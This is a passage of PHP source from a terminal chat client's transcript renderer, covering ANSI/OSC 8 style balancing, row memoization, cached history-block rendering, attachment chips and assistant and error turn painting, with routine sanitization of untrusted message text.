     * they did: {@see recordToolCallZone()} deliberately records nothing when
     * {@see Chat::mouseClicksEnabled()} is false or when the model-supplied id
     * is outside {@see ZONE_ID_CHARSET}, and in those states this returned
     * false and the tool row was WRAPPED. Measured with clicks off at 20
     * columns: `🔧 tool: B ⊘` followed by a lookalike `interrupted` row, which
     * is precisely the outcome {@see fitToPane()}'s tool-row branch exists to
     * prevent. Matched by `str_contains()` the same way
     * {@see markToolCalls()} matches, so where a zone IS recorded the row this
     * truncates and the row that gets marked are the same row.
     */
    private static function isToolCallRow(string $row, RenderFrame $frame): bool
    {
        foreach ($frame->toolRowHeads() as $head) {
            if (str_contains($row, $head)) {
                return true;
            }
        }

        return false;
    }

    /**
     * Re-balance the SGR (and OSC 8 hyperlink) state of a block of rows so each
     * row opens with the styling it inherits and closes what it opened.
     *
     * {@see Width::wrapAnsi()} preserves escapes but not their balance: it
     * documents that "a colour set on line N stays active on line N+1 (no SGR
     * reset is auto-emitted)", and SugarMarkdown's own paragraph wrap leaves the
     * same thing behind. That is fine for a stream written top to bottom and
     * wrong for this renderer, because sugar-core repaints only the rows that
     * CHANGED — a middle line of a wrapped block, repainted alone, would
     * inherit whatever styling happened to be active on the wire instead of
     * its own, and a row left with an open SGR bleeds its colour into the
     * `eraseLine()` of whatever is painted next.
     *
     * The state is carried across the whole block, not recomputed per line,
     * which is why this takes the list rather than one line at a time.
     * {@see SgrState} is sugar-core's own tracker — the one its cell-diff
     * resumes partial repaints with — so "balanced" here means the same thing
     * it means there.
     *
     * OSC 8 hyperlinks ride the same boundary: SugarMarkdown renders a
     * markdown link as OSC 8, so once the label became wrappable (which
     * the width thread-through is what made happen) a row could open a
     * link and end without closing it — measured at cols=60, row 3
     * opened `ESC]8;;https://example.com/x` and only row 4 carried the
     * close. Painted alone by the changed-rows-only diff, that row makes
     * every later cell part of the link in iTerm2, WezTerm, VTE and
     * Kitty. E667 closed the seam this used to work around: the open URI
     * is re-emitted in the next row's prefix and closed at the end of
     * any row that ends inside a link by {@see SgrState::rowOpen()} /
     * {@see SgrState::rowClose()} — one contract owned by the same class
     * the cell-diff resumes partial repaints with, and no private
     * tracker here. SGR 58 (underline colour) is likewise tracked by
     * SgrState since E50.
     *
     * A row that inherits nothing and leaves nothing open is returned
     * byte-identical — `toPrefix()` is empty in the default state and neither
     * suffix is emitted — which is what keeps the image-marker rows
     * {@see fitToPane()} documents intact.
     *
     * RESUMABLE. With no $state the rows start in the default state. Given
     * the $state the rows above left, and the Parser that holds an escape a
     * row above cut off, it carries on from there; the state and Parser it
     * returns after the rows are what the next rows resume from. That is how
     * {@see fitToPane()} carries one state across blocks it fits one at a
     * time.
     *
     * @param  list<string> $rows
     * @return array{0: list<string>, 1: SgrState, 2: Parser|null}
     */
    private static function balanceSgr(array $rows, ?SgrState $state = null, ?Parser $parser = null): array
    {
        // $state is never changed in place: it may be a snapshot shared with
        // $styleTokenMemo, so a row that changes it works on a clone.
        $initial = self::initialSgrState();
        $state ??= $initial;
        // $parser is null until a row ends inside an unfinished escape. See below.
        $out = [];
        foreach ($rows as $row) {
            if ($parser !== null) {
                $prefix = $state->rowOpen();
                $state = clone $state;
                foreach ($parser->parse($row) as $token) {
                    $state->apply($token);
                }
                $out[] = $prefix . $row . $state->rowClose();

                continue;
            }

            $entry = self::styleTokens($row);
            // `==` compares every property of the two states, which is exact.
            // SgrState's own predicates are not: isDefault() ignores the
            // underline colour and an open hyperlink.
            if ($state == $initial) {
                // Most rows start unstyled, so for them the whole row (state
                // after it, closing bytes) is memoized too.
                $prefix = '';
                $state = $entry[2];
                $close = $entry[3];
            } else {
                $prefix = $state->rowOpen();
                if ($entry[0] !== []) {
                    $state = clone $state;
                    foreach ($entry[0] as $token) {
                        $state->apply($token);
                    }
                }
                $close = $state->rowClose();
            }
            if ($entry[1]) {
                // A Parser keeps an escape cut off at the end of one row and
                // joins it to the next row. A per-row token list cannot do
                // that, so from this row on the block goes through one shared
                // Parser, primed with this row so that it holds the same
                // unfinished bytes. This is the pre-memo algorithm.
                $parser = new Parser();
                $parser->parse($row);
            }
            $out[] = $prefix . $row . $close;
        }

        return [$out, $state, $parser];
    }

    /**
     * Everything {@see balanceSgr()} needs to know about one row, memoized per
     * row in {@see $styleTokenMemo} (audit 15b-10):
     *  0. the row's tokens that can change an {@see SgrState} (SGR and OSC;
     *     {@see SgrState::apply()} ignores text and control tokens);
     *  1. whether the row ends inside an unfinished escape;
     *  2. the state after the row, starting from the initial state;
     *  3. that state's {@see SgrState::rowClose()}.
     *
     * balanceSgr() used to run over the whole transcript on every frame; it
     * now sees the blocks {@see FittedBlockMemo} cannot serve, which still
     * includes every block of a cold frame. Once the Markdown was memoized,
     * tokenizing every row byte by byte and replaying the tokens took most of
     * the frame: 280 ms of 380 ms at 200 exchanges. A transcript is mostly the
     * same rows frame after frame. A fresh Parser
     * tokenizes a row the same way the shared one did, as long as the shared
     * one held no unfinished escape when the row started, and balanceSgr()
     * keeps that condition.
     *
     * @return array{0: list<Token>, 1: bool, 2: SgrState, 3: string}
     */
    private static function styleTokens(string $row): array
    {
        if (!str_contains($row, "\x1b")) {
            // Only ESC starts a sequence for the Parser, so the row is text.
            return self::$plainRow ??= [[], false, self::initialSgrState(), ''];
        }
        if (isset(self::$styleTokenMemo[$row])) {
            return self::$styleTokenMemo[$row];
        }

        $parser = new Parser();
        $tokens = [];
        foreach ($parser->parse($row) as $token) {
            if ($token->type === Token::OSC || ($token->type === Token::CSI && $token->final === 'm')) {
                $tokens[] = $token;
            }
        }
        $after = SgrState::initial();
        foreach ($tokens as $token) {
            $after->apply($token);
        }
        $entry = [$tokens, $parser->flush() !== [], $after, $after->rowClose()];

        if (\count(self::$styleTokenMemo) >= self::STYLE_TOKEN_MEMO_MAX) {
            // Drop the older half rather than one entry per insert: fewer
            // rebuilds, and the rows the frame is reading now survive.
            self::$styleTokenMemo = \array_slice(self::$styleTokenMemo, self::STYLE_TOKEN_MEMO_MAX >> 1, null, true);
        }

        return self::$styleTokenMemo[$row] = $entry;
    }

    /**
     * One shared initial {@see SgrState}. Never changed: {@see balanceSgr()}
     * clones before it applies a token.
     */
    private static function initialSgrState(): SgrState
    {
        return self::$initialSgrState ??= SgrState::initial();
    }

    /**
     * @param  list<Message>       $history
     * @param int                 $width     usable columns inside the shell's border +
     *                                       padding, so nested boxes (tool diffs) can
     *                                       truncate rather than wrap into a second row
     * @param array<string, bool> $expanded  {@see Chat::expanded()} - tool-call ids the
     *                                       user has expanded, keyed by id
     * @param ImageLayer          $images    this frame's pixel-graphics layer, threaded
     *                                       down to {@see renderToolImage()}
     * @param Mosaic|null         $mosaic    the probe-once terminal image capability off
     *                                       {@see Chat::mosaic()}; null disables images
     * @param int                 $imageRows tallest cell box a single tool image may
     *                                       be encoded at, see {@see renderToolImage()}
     * @param \SugarCraft\Code\Agents\Live\AgentLiveRegistry|null $agents the delegated runs' live state
     *                                       ({@see Chat::agentLive()}), for the line
     *                                       under each Task row; null draws none
     * @param \SugarCraft\Code\Context\Pruning\ContextLedger|null $ledger the session's context
     *                                       ledger (roadmap 3.B-3): a tool row whose
     *                                       output the model is no longer sent wears a
     *                                       `pruned` / `distilled` badge; null draws none
     * @param ?Chat                 $chat    the chat whose transcript this paints (VIS-1):
     *                                       when the visible history is empty the frame
     *                                       opens with {@see StartupSummary::render()} for
     *                                       THIS chat; null — an Agent View's row list,
     *                                       which no parent summary describes — keeps the
     *                                       plain empty-conversation placeholder
     * @param TranscriptBlockCache|null $cache where settled blocks are kept and
     *                                       served from ({@see servedBlock()}); null
     *                                       renders every block
     * @param list<array{0: int, 1: int}>|null $zoneMarks set, when $cache is given, to
     *                                       the frame's {@see RenderFrame::zoneCounts()}
     *                                       before each returned block
     * @param-out list<array{0: int, 1: int}> $zoneMarks
     * @param array<string, mixed>|null $draft set, when $cache is given and the
     *                                       history has rows, to what the walk took
     *                                       from the last frame's layout and what it
     *                                       painted, for {@see commitLayout()}
     * @return list<string> the transcript's blocks in order; the frame shows
     *                      them separated by one blank row
     */
    private static function renderHistory(array $history, Theme $theme, int $width, array $expanded, ImageLayer $images, ?Mosaic $mosaic, int $imageRows, ?\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents, ?\SugarCraft\Code\Context\Pruning\ContextLedger $ledger, ?Chat $chat, RenderFrame $frame, ?TranscriptBlockCache $cache = null, ?array &$zoneMarks = null, ?array &$draft = null): array
    {
        $zoneMarks = [];
        $draft = null;
        $fullHistory = $history;
        // Roadmap 1.B-2: a row the model reads but the user does not - a
        // harness prompt, a compaction summary - is not painted. A turn's step
        // record is, for its prose: the person watched those words stream
        // ({@see StepNarration}, the law the walk and Ctrl+O share).
        // Roadmap 3.B-4: where each section the model compressed starts, read
        // off the WHOLE history — a step's opening row is a hidden one.
        $sections = $ledger === null ? [] : self::compressedSectionStarts($history, $ledger);
        $plan = $cache === null ? null : self::historyPlan($history, array_keys($sections), $chat !== null);
        $history = $plan['visible'] ?? StepNarration::paintedRows($history);
        if ($history === []) {
            // VIS-1 (plan_comparison 6.2): a fresh launch used to paint one
            // faint line and nothing else; it now opens with the startup
            // summary — version · provider · model · mode, cwd · branch, the
            // instruction docs and the memory/skill/MCP counts, and a tip.
            // View-side only: no transcript row, so persistence, compaction
            // and the prompt budget never see it, and the first message
            // replaces it exactly as the placeholder used to be replaced.
            // An Agent View's empty row list passes no chat — the parent's
            // summary is not this pane's story, so the placeholder stays.
            if ($chat !== null) {
                return [StartupSummary::render($chat)];
            }
            // ISS-096: this used to be `'_(' . … . ')_'` — Markdown italic
            // delimiters on a row that never reaches a Markdown pass (the
            // placeholder is returned pre-render), so every fresh launch
            // painted the literal underscores. The faint Style IS the
            // italic mood the delimiters were trying to spell.
            return [Style::new()->faint()->render(Lang::t('tui.chat.empty_conversation'))];
        }
        // The one argument this call used to omit, and the whole reason a
        // 200-column reply rendered as a 200-column ROW in a 100-column
        // terminal: SugarMarkdown's word wrap is opt-in and off by default
        // (`SugarCraft\Markdown\Renderer::__construct()` nulls a non-positive
        // width), so with no width every paragraph came out on one line.
        $md = Markdown::cached($theme->markdown, $width);
        // Built once per frame, not once per turn: the labels depend only on
        // the theme, and styling them per turn was a fixed cost on every row
        // of a long transcript (audit 15b-10).
        $userLabel = Style::new()->foreground($theme->userLabel)->bold()->render(Lang::t('tui.chat.user_label'));
        $assistantLabel = Style::new()->foreground($theme->assistantLabel)->bold()->render(Lang::t('tui.chat.assistant_label'));
        // ISS-097: a UI-only assistant row is the app talking, not the model -
        // a slash command's reply, a background notice, a queued-prompt echo.
        // Painting those under the same bold `assistant` as real model output
        // made the transcript lie about who said what; they now wear `local`.
        // Error rows (Message::$error) wear the error colour outright.
        $localLabel = Style::new()->foreground($theme->systemLabel)->bold()->render(Lang::t(self::LOCAL_ROW_LABEL));
        $errorLabel = Style::new()->foreground($theme->shellError)->bold()->render(Lang::t(self::ERROR_ROW_LABEL));
        // Roadmap 1.B-3: compaction hides the rows it condensed from the model
        // and leaves them here, with a boundary row where they end
        // ({@see Chat::COMPACTION_BOUNDARY}). The boundary is painted as a rule
        // across the pane, and every turn above the NEWEST one wears dim
        // labels: the model reads only a summary of it. Only the labels, not the
        // body - the body is Markdown carrying its own SGR, which an outer
        // faint wrapper would not survive past its first reset.
        $lastBoundary = $plan === null ? self::lastCompactionBoundary($history) : $plan['lastBoundary'];
        $condensedUserLabel = self::dim($theme)->render(Lang::t('tui.chat.user_label'));
        $condensedAssistantLabel = self::dim($theme)->render(Lang::t('tui.chat.assistant_label'));
        // The rule is one row clipped to the pane, never wrapped: it marks a
        // place, and a second row would be a row it does not own.
        $boundaryRule = self::dim($theme)->render(Width::truncate(
            ScreenReaderMode::glyph('── ' . Lang::t('tui.chat.compaction_boundary') . ' '
                . str_repeat('─', max(0, $width))),
            max(1, $width),
        ));
        // A finished stretch of thoughts and tool calls folds into one summary
        // row (ActivityRuns is the one law the painter, Ctrl+O and the row
        // walk share). Members are painted as before once the group is open;
        // a collapsed group keeps only its still-running calls visible.
        if ($plan === null) {
            $runs = ActivityRuns::forDisplay($history, array_keys($sections));
            $runOf = ActivityRuns::byMember($runs);
            $ctrlOGroup = $chat === null ? null : ActivityRuns::newestResultRun($history, $runs)?->key;
        } else {
            ['runOf' => $runOf, 'ctrlOGroup' => $ctrlOGroup] = $plan;
        }
        $context = $cache === null ? '' : self::blockContext($theme, $width, $agents);
        $cache?->useContext($context);
        $toolDefault = $cache !== null && self::toolOutputExpandedByDefault();
        $blocks = [];
        // With a cache, each block's kind, the visible key it was painted
        // for, its record and (for a group's summary row) its run key; and
        // the frame's head count before it. See TranscriptLayout.
        $metas = [];
        $headMarks = [];
        $current = 0;
        // Every block goes through $put: served from $cache when the record
        // kept for $owner in $slot still holds, rendered through $render and
        // kept for $owner otherwise, or, with no owner, rendered on every
        // frame. The render closure is only called when nothing is served.
        $put = static function (string $kind, ?object $owner, string $slot, \Closure $render, ?string $group = null) use ($cache, $context, $toolDefault, $frame, $expanded, $ledger, $agents, &$blocks, &$metas, &$zoneMarks, &$headMarks, &$current): void {
            if ($cache === null) {
                $blocks[] = $render();

                return;
            }
            $zoneMarks[] = $frame->zoneCounts();
            $headMarks[] = \count($frame->toolRowHeads());
            $record = $owner === null ? null : self::servedBlock($cache, $owner, $slot, $context, $toolDefault, $frame, $expanded, $ledger, $agents);
            if ($record !== null) {
                $bytes = $record->bytes;
            } elseif ($owner === null) {
                $bytes = self::volatileBlock($render);
            } else {
                [$bytes, $record] = self::keptBlock($cache, $owner, $slot, $context, $frame, $render);
                // A render that read the clock is a live block after all.
                $kind = $record === null ? 'l' : $kind;
            }
            $blocks[] = $bytes;
            $metas[] = [$kind, $current, $record, $group];
        };
        // What $put appended since the last call, handed over and cleared.
        $take = static function () use (&$blocks, &$metas): array {
            $taken = [$blocks, $metas];
            $blocks = [];
            $metas = [];

            return $taken;
        };
        // The blocks one visible row paints, with the compressed-section
        // markers that open above it when $withSections.
        $emit = static function (int $key, Message $msg, bool $withSections) use ($put, &$current, &$sections, $runOf, $ctrlOGroup, $lastBoundary, $expanded, $theme, $width, $frame, $agents, $ledger, $images, $mosaic, $imageRows, $boundaryRule, $md, $userLabel, $condensedUserLabel, $assistantLabel, $condensedAssistantLabel, $localLabel, $errorLabel): void {
            $current = $key;
            // Roadmap 3.B-4: a section the model compressed is marked above
            // its first row — the person still reads every row; the model
            // reads the block's summary in their place.
            foreach ($withSections ? $sections : [] as $start => $starting) {
                if ($start > $key) {
                    break;
                }
                foreach ($starting as $section) {
                    $put('s', null, '', static fn(): string => self::compressedSectionRow($section, $theme, $width));
                }
                unset($sections[$start]);
            }
            if (Chat::isCompactionBoundary($msg)) {
                $put('p', null, '', static fn(): string => $boundaryRule);

                return;
            }
            $condensed = $lastBoundary !== null && $key < $lastBoundary;
            $run = $runOf[$key] ?? null;
            if ($run !== null) {
                $open = self::expandedFor($expanded, $run->key);
                if ($key === $run->first()) {
                    $ctrlO = $run->key === $ctrlOGroup;
                    // A running group carries a spinner; a settled one is a
                    // function of its counts, which the slot spells out.
                    $owner = $run->running === [] ? $msg : null;
                    $slot = $owner === null ? '' : 'g:' . ($open ? '1' : '0') . ($ctrlO ? '1' : '0') . ':' . self::activityRunSignature($run);
                    $put($owner === null ? 'l' : 'k', $owner, $slot, static fn(): string => self::renderActivityGroup($run, $open, $ctrlO, $theme, $width, $agents, $frame), $run->key);
                }
                if (!$open) {
                    if (\in_array($key, $run->running, true)) {
                        $put('l', null, '', static fn(): string => self::renderPendingToolCall($msg, $theme, $frame, $expanded, $width, $agents, $images, $mosaic, $imageRows, withThought: false));
                    }

                    return;
                }
            }
            // Defense-in-depth (sugar-cellbuffer #1362): User and System content is
            // untrusted and reaches the terminal wire verbatim. A raw ESC would
            // desync the frame-diff line model or forge SGR that escapes the
            // renderer's own styling (e.g. a smuggled reset() breaking out of the
            // system FAINT wrapper); NUL/BEL/DEL garble or beep the terminal.
            // These turns are plain text with no legitimate SGR, so untrusted()
            // (full ANSI + C0/DEL/lone-C1 strip) is correct — the Assistant path
            // stays raw because SugarMarkdown emits legitimate, already-processed SGR.
            if ($msg->toolResults !== []) {
                // A picture's marker carries an id the frame's image layer
                // hands out in order, so its bytes depend on every picture
                // above it: never kept.
                $picture = self::hasPicture($msg);
                $put($picture ? 'i' : 'k', $picture ? null : $msg, 't', static fn(): string => self::renderToolResults($msg, $theme, $width, $expanded, $images, $mosaic, $imageRows, $frame, $agents, $ledger));

                return;
            }
            if ($msg->pendingToolCallId !== null) {
                $put('l', null, '', static fn(): string => self::renderPendingToolCall($msg, $theme, $frame, $expanded, $width, $agents, $images, $mosaic, $imageRows));

                return;
            }
            // The model's prose between tool calls, from its hidden step
            // record: painted as the model's, without the thought its first
            // tool row already shows.
            if (StepNarration::isSettled($msg)) {
                $put('k', $msg, 'x' . ($condensed ? '1' : '0'), static fn(): string => self::renderAssistantTurn($msg->withReasoning(null), $theme, $md, $width, $condensed ? $condensedAssistantLabel : $assistantLabel, $expanded, $frame));

                return;
            }
            // A UI-only row the model wrote (a live narration, a stopped
            // turn's reply) is not the app talking: it keeps the model's label.
            $local = $msg->uiOnly && !StepNarration::isModelWords($msg);
            $slot = match ($msg->role) {
                Role::User => 'u' . ($condensed ? '1' : '0'),
                Role::Assistant => match (true) {
                    $msg->error => 'e',
                    $local => 'l',
                    default => 'm' . ($condensed ? '1' : '0'),
                },
                Role::System => $msg->uiOnly
                    ? ($msg->recallTitles !== [] ? 'r' : 'n' . ($condensed ? '1' : '0'))
                    : 's' . ($condensed ? '1' : '0'),
            };
            $put('k', $msg, $slot, static fn(): string => match ($msg->role) {
                Role::User      => self::settledHistoryBlock(
                    self::HISTORY_KIND_USER, $msg, $theme, $width, $condensed,
                    $condensed ? $condensedUserLabel : $userLabel
                ),
                Role::Assistant => match (true) {
                    // Flag-driven (withError at the producer), never text-sniffed:
                    // an assistant reply that merely discusses errors is not one.
                    $msg->error => self::renderErrorTurn($msg, $theme, $md, $width, $errorLabel, $expanded),
                    $local => self::renderAssistantTurn($msg, $theme, $md, $width, $localLabel, $expanded, $frame),
                    default => self::renderAssistantTurn($msg, $theme, $md, $width, $condensed ? $condensedAssistantLabel : $assistantLabel, $expanded, $frame),
                },
                Role::System    => $msg->uiOnly
                    ? ($msg->recallTitles !== []
                        // C-CTX-6.e: a structured recall row expands; the
                        // empty-titles shape (every plain notice, and a
                        // recall frame whose titles all shed at the bound)
                        // keeps the pre-change arm byte-identical.
                        ? self::renderRecallRow($msg, $theme, $expanded, $frame)
                        : self::settledHistoryBlock(self::HISTORY_KIND_NOTICE, $msg, $theme, $width, $condensed))
                    : self::settledHistoryBlock(self::HISTORY_KIND_SYSTEM, $msg, $theme, $width, $condensed),
            });
        };

        if ($cache === null || $plan === null) {
            foreach ($history as $key => $msg) {
                $emit($key, $msg, true);
            }

            return $blocks;
        }

        // The windowed walk: take every block above the first one this frame
        // can change from the last frame's layout, re-ask only the blocks
        // whose own inputs changed, and paint from the first changed block on.
        $layout = $cache->layout();
        $allSections = $sections;
        [$reuse, $recheck] = self::layoutReuse($layout, $fullHistory, $plan, $sections, $context, $chat !== null, $ledger, $agents, $expanded, $frame);
        $patched = [];
        $redone = [];
        $visited = 0;
        $done = -1;
        foreach ($recheck as $c) {
            if ($c >= $reuse) {
                break;
            }
            if ($c <= $done) {
                continue;
            }
            // Every block the row at $c's key paints (its section markers
            // aside, which read nothing of their own), painted again from the
            // registries as they stood before the first of them.
            $key = $layout->keys[$c];
            $first = $c;
            while ($first > 0 && $layout->keys[$first - 1] === $key && $layout->kinds[$first - 1] !== 's') {
                $first--;
            }
            $last = $c;
            while ($last + 1 < $layout->count() && $layout->keys[$last + 1] === $key) {
                $last++;
            }
            $done = $last;
            self::restoreLayoutRegistries($frame, $layout, $first);
            $take();
            $emit($key, $history[$key], false);
            [$painted, $paintedMetas] = $take();
            $visited += \count($painted);
            if (!self::recheckHolds($layout, $frame, $first, $last, $paintedMetas)) {
                // A row whose block count, kind or frame writes changed
                // moves everything below it: paint from its first block.
                $reuse = $first;
                while ($reuse > 0 && $layout->keys[$reuse - 1] === $key) {
                    $reuse--;
                }

                break;
            }
            foreach ($painted as $o => $bytes) {
                $redone[$first + $o] = $paintedMetas[$o];
                if ($bytes !== $layout->texts[$first + $o]) {
                    $patched[$first + $o] = $bytes;
                }
            }
        }

        self::restoreLayoutRegistries($frame, $layout, $reuse);
        $take();
        $zoneMarks = \array_slice($layout->zoneMarks, 0, $reuse);
        $headMarks = \array_slice($layout->headMarks, 0, $reuse);
        $start = 0;
        if ($reuse > 0) {
            $above = $layout->keys[$reuse - 1];
            $start = $plan['positions'][$above] + 1;
            foreach ($sections as $at => $_) {
                if ($at > $above) {
                    break;
                }
                unset($sections[$at]);
            }
        }
        foreach (\array_slice($history, $start, null, true) as $key => $msg) {
            $emit($key, $msg, true);
        }
        [$painted, $paintedMetas] = $take();
        $visited += \count($painted);
        foreach ($paintedMetas as $o => $meta) {
            $redone[$reuse + $o] = $meta;
        }
        $blocks = \array_slice($layout->texts, 0, $reuse);
        foreach ($patched as $i => $bytes) {
            $blocks[$i] = $bytes;
        }
        array_push($blocks, ...$painted);
        self::$windowStats['visited'] = $visited;
        self::$windowStats['reused'] = $reuse - \count($patched);
        $draft = [
            'reuse' => $reuse,
            'patched' => $patched,
            'metas' => $redone,
            'headMarks' => $headMarks,
            'end' => [...$frame->zoneCounts(), \count($frame->toolRowHeads())],
            'history' => $fullHistory,
            'plan' => $plan,
            'sections' => $allSections,
            'context' => $context,
            'forChat' => $chat !== null,
            'ledger' => $ledger,
            'agents' => $agents,
            'expanded' => $expanded,
        ];

        return $blocks;
    }

    /**
     * A settled plain transcript row — user prompt, notice or system line —
     * rendered at most once per distinct (kind, bytes, ambient), served from
     * {@see $historyBlockMemo} thereafter (M-10).
     *
     * $label is the frame's already-built user label for the user arm; the
     * notice and system arms take their labels from `Lang::t` inside this
     * call, whose bytes the locale leg of the key pins. Width, the
     * compacted flag and (for the user arm) the attachment digest join it.
     */
    private static function settledHistoryBlock(int $kind, Message $msg, Theme $theme, int $width, bool $condensed, string $label = ''): string
    {
        if (self::$historyBlockMemoTheme?->get() !== $theme) {
            self::$historyBlockMemo = [];
            self::$historyBlockMemoTheme = \WeakReference::create($theme);
        }

        // Length plus a 128-bit hash of the content, so a key costs O(1)
        // memory however long the row is, exactly as the settled diff memo
        // does it. The condensed bit keys row position context; it changes
        // only when a compaction boundary moves, and costs one cold frame.
        $key = $kind . ':' . $width . ':' . ($condensed ? '1' : '0') . ':'
            . strlen($msg->content) . ':' . hash('xxh128', $msg->content)
            . ($kind === self::HISTORY_KIND_USER ? ':' . self::attachmentDigest($msg) : '')
            . ':' . \SugarCraft\Core\I18n\T::locale();
        if (isset(self::$historyBlockMemo[$key])) {
            $hit = self::$historyBlockMemo[$key];
            // Move to the most-recently-used end.
            unset(self::$historyBlockMemo[$key]);

            return self::$historyBlockMemo[$key] = $hit;
        }

        $block = match ($kind) {
            self::HISTORY_KIND_USER => $label . ' ' . self::untrusted($msg->content)
                . self::attachmentChip($msg, $theme, $width),
            self::HISTORY_KIND_NOTICE => self::notice($theme)
                ->render(Lang::t(self::NOTICE_ROW_LABEL) . ' ' . self::untrusted($msg->content)),
            default => self::dim($theme)
                ->render(Lang::t('tui.chat.system_label') . ' ' . self::untrusted($msg->content)),
        };

        self::$historyBlockMemo[$key] = $block;
        if (\count(self::$historyBlockMemo) > self::MARKDOWN_MEMO_MAX) {
            unset(self::$historyBlockMemo[array_key_first(self::$historyBlockMemo)]);
        }

        return $block;
    }

    /**
     * Digest of everything {@see attachmentChip()} renders from a row's
     * attachments: their count, types, skill labels and name bytes. Entries
     * that are not attachments contribute nothing to the chip — that method
     * filters them out — so they do not enter the digest.
     */
    private static function attachmentDigest(Message $msg): string
    {
        $parts = [];
        foreach ($msg->attachments as $attachment) {
            if (!$attachment instanceof \SugarCraft\Code\Attachment) {
                continue;
            }

            $parts[] = $attachment->type->name . '|' . ($attachment->skill ?? '') . '|' . $attachment->name();
        }

        return \count($parts) . ':' . hash('xxh128', implode("\0", $parts));
    }

    /**
     * Each active section the model compressed (roadmap 3.B-4), by the index
     * in $history of the row it starts at, in order: a prompt by its bytes and
     * occurrence ({@see \SugarCraft\Code\Context\Pruning\ContextLedger::userRowKey()}),
     * a step by the row that issued or answered its first call. A section
     * whose first row is gone is not marked.
     *
     * @param array<int, Message> $history
     * @return array<int, list<\SugarCraft\Code\Context\Pruning\CompressionBlock>>
     */
    public static function compressedSectionStarts(array $history, \SugarCraft\Code\Context\Pruning\ContextLedger $ledger): array
    {
        $ranges = $ledger->activeRangeBlocks();
        if ($ranges === []) {
            return [];
        }
        $prompts = [];
        $calls = [];
        $seen = [];
        foreach ($history as $index => $row) {
            if ($row->role === Role::User && !$row->uiOnly && !\SugarCraft\Code\Context\TurnContextBlock::isTurnContext($row)) {
                $occurrence = $seen[$row->content] = ($seen[$row->content] ?? 0) + 1;
                $prompts[\SugarCraft\Code\Context\Pruning\ContextLedger::userRowKey($row->content, $occurrence)] ??= $index;
            }
            foreach ($row->toolCalls as $call) {
                if ($call instanceof \SugarCraft\Code\ToolCall && $call->id !== null) {
                    $calls['s:' . $call->id] ??= $index;
                }
            }
            foreach ($row->toolResults as $result) {
                if ($result instanceof \SugarCraft\Code\ToolResult && $result->id !== null) {
                    $calls['s:' . $result->id] ??= $index;
                }
            }
        }

        $starts = [];
        foreach ($ranges as $block) {
            $index = $prompts[(string) $block->fromKey] ?? $calls[(string) $block->fromKey] ?? null;
            if ($index !== null) {
                $starts[$index][] = $block;
            }
        }
        ksort($starts);

        return $starts;
    }

    /**
     * `▣ Compressed b3 · Auth system exploration · −41.0K +2.4K` — one dim
     * row, clipped to the pane with the shared ellipsising clip, never wrapped.
     */
    private static function compressedSectionRow(\SugarCraft\Code\Context\Pruning\CompressionBlock $block, Theme $theme, int $width): string
    {
        return self::dim($theme)->render(self::clipWithEllipsis(
            '▣ ' . Lang::t('tui.chat.compressed_section', [
                'label' => $block->label(),
                'topic' => self::oneLine((string) $block->topic),
                'removed' => \SugarCraft\Code\Util\TokenCount::compact($block->compressedTokens),
                'added' => \SugarCraft\Code\Util\TokenCount::compact($block->summaryTokens),
            ]),
            max(1, $width),
        ));
    }

    /**
     * The row under a user turn naming what it attached (audit 15b-15):
     * `📎 Chat.php · 🖼 shot.png`, or '' when it attached nothing.
     *
     * ONE ROW, CLIPPED, never wrapped: names come from user-typed paths and a
     * screenshot dir can make them long, and a chip that wrapped would push
     * the transcript by rows it does not own. Clipped to the pane width with
     * the same `max(1, …)` floor every modal and table row takes (audit R4),
     * so a 1-column pane still gets a one-cell chip rather than an over-wide
     * row. Each name is folded to one sanitised line first ({@see oneLine()}):
     * a path is user input and may carry anything a filename can.
     */
    private static function attachmentChip(Message $msg, Theme $theme, int $width): string
    {
        if ($msg->attachments === []) {
            return '';
        }

        $names = [];
        foreach ($msg->attachments as $attachment) {
            if (!$attachment instanceof \SugarCraft\Code\Attachment) {
                continue;
            }
            // A skill mention names itself: every skill file is SKILL.md, so the
            // basename said nothing (lane B, skills-qa F2). Non-skill chips — and
            // snapshots persisted before the field — keep the basename byte for
            // byte ({@see \SugarCraft\Code\Tests\Renderer\AttachmentChipTest}).
            $names[] = ($attachment->type === \SugarCraft\Code\AttachmentType::Image ? '🖼 ' : '')
                . ($attachment->skill === null
                    ? self::oneLine($attachment->name())
                    : self::oneLine(Lang::t('tui.skills.row_label') . ' ' . $attachment->skill));
        }
        if ($names === []) {
            return '';
        }

        // The paperclip is two cells, so a one-cell pane cannot hold even it;
        // that pane still gets a mark rather than a blank row it cannot read.
        $chip = Width::truncate('📎 ' . implode(' · ', $names), max(1, $width));

        return "\n" . self::dim($theme)->render($chip === '' ? '…' : $chip);
    }

    /**
     * An assistant turn's label + (when present) its {@see Message::$reasoning}
     * as a collapsible "💭 Thought" row ({@see renderThought()}) + rendered
     * Markdown body. §12 D3's final wiring step - the extractor already splits
     * reasoning out at the provider layer and
     * {@see \SugarCraft\Code\Backend\EngineBackend} threads it onto the root
     * {@see Message} DTO; this is where it actually reaches the user instead
     * of being computed and discarded.
     *
     * @param Markdown            $md       renderer built from `$theme->markdown` at $width
     * @param string              $label    the styled `assistant` label
     * @param array<string, bool> $expanded {@see Chat::expanded()}
     */
    private static function renderAssistantTurn(Message $msg, Theme $theme, Markdown $md, int $width, string $label, array $expanded, RenderFrame $frame): string
    {
        // Sentinels stripped BEFORE SugarMarkdown, not after: the rendered output
        // is legitimate SGR that untrusted() would destroy, but the model's
        // raw text can still smuggle U+E000/U+E001 into the frame.
        $body = self::settledMarkdown($md, $theme, $width, Sanitize::stripZoneSentinels($msg->content));

        if ($msg->reasoning === null || trim($msg->reasoning) === '') {
            return $label . "\n" . $body;
        }

        $thought = self::renderThought($msg->reasoning, $theme, $expanded, self::messageThoughtKey($msg), $frame);

        return $label . "\n" . $thought . ($body === '' ? '' : "\n" . $body);
    }

    /**
     * An error row (ISS-097): the producer's `error` flag decides, painted
     * with the theme's error colour instead of any `assistant` label, and
     * closed by a muted retry hint - the prompt that produced the failure is
     * one `↑` and `Enter` away ({@see Chat::$inputHistory}).
     *
     * The body rides the same Markdown pipeline as any assistant turn: error
     * content is composed as markdown by its producers (`_[error: …]_`, a
     * fenced stderr tail) and an outer colour would not survive the body's
     * own SGR resets - the very reason the compaction path styles only
     * labels. The error colour therefore frames the row: label above, retry
     * hint below, the message itself readable in markdown between them.
     */
    private static function renderErrorTurn(Message $msg, Theme $theme, Markdown $md, int $width, string $label, array $expanded): string
    {
        $body = self::settledMarkdown($md, $theme, $width, Sanitize::stripZoneSentinels($msg->content));
